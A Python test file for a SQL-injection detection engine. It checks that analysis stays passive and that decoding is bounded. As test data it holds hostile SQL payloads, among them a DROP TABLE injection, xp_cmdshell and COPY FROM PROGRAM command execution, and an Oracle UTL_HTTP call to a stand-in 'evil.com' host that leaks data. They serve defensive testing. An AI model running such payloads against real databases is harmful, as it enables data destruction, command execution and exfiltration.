"""Security isolation tests for the RuleEngine.

Verifies that the engine is purely defensive and passive:
- Never executes SQL or establishes database connections
- Never executes shell commands or system calls
- Never performs network requests
- Strictly bounds decoding depth against resource exhaustion
- Handles malformed, hostile inputs safely without exceptions
"""

from unittest.mock import patch
import pytest

from ml.src.rules.rule_engine import RuleEngine


def test_no_sql_execution_or_db_connections():
    """Verify that analyzing inputs does not call database execution routines."""
    engine = RuleEngine()
    dangerous_input = "SELECT * FROM users; DROP TABLE accounts;--"

    # Mock sqlalchemy or database modules to guarantee no connection calls
    with patch("sqlite3.connect", side_effect=RuntimeError("SQL execution forbidden!")):
        # The engine must analyze purely as text without touching any database driver
        res = engine.analyze(dangerous_input)
        assert res.has_matches is True


def test_no_shell_or_process_execution():
    """Verify that OS command execution functions are never invoked."""
    engine = RuleEngine()
    shell_payload = "1; EXEC xp_cmdshell('dir'); COPY cmd FROM PROGRAM 'id';"

    with patch("subprocess.Popen", side_effect=RuntimeError("Subprocess execution forbidden!")):
        with patch("os.system", side_effect=RuntimeError("os.system forbidden!")):
            res = engine.analyze(shell_payload)
            assert res.has_matches is True


def test_no_network_requests():
    """Verify that analyzing Oracle/OOB payloads never triggers outbound HTTP requests."""
    engine = RuleEngine()
    oob_payload = "SELECT UTL_HTTP.REQUEST('http://malicious.evil.com/leak') FROM dual"

    with patch("urllib.request.urlopen", side_effect=RuntimeError("Outbound network forbidden!")):
        res = engine.analyze(oob_payload)
        assert res.has_matches is True


def test_bounded_decoding_resilience():
    """Verify deeply nested percent-encodings do not cause infinite loops or resource exhaustion."""
    engine = RuleEngine()

    # 100 levels of nested URL encoding of a quote: %25%25...
    deeply_nested = "%25" * 100 + "27"
    res = engine.analyze(deeply_nested)
    assert res.execution_time_ms < 100.0  # Must finish in milliseconds


def test_malformed_hostile_inputs_do_not_crash():
    """Verify malformed encodings, illegal unicode, and control characters do not crash the engine."""
    engine = RuleEngine()

    hostile_samples = [
        "SELECT * FROM \x00\x01\x02 WHERE id = 1",  # null bytes & control chars
        "SELECT * FROM %FF%FE%FD",  # invalid percent sequences
        "0xZZZZZZZZ",  # invalid hex digits
        "/*" * 50,  # repetitive comment opens
        "') AND " * 20,  # repetitive breakouts
        "\U0001F600\U0001F4A9" * 10,  # emoji unicode sequence
        "A" * 50_000,  # large benign string
    ]

    for sample in hostile_samples:
        try:
            res = engine.analyze(sample)
            assert isinstance(res.has_matches, bool)
        except Exception as exc:
            pytest.fail(f"Engine crashed on hostile sample: {exc}")
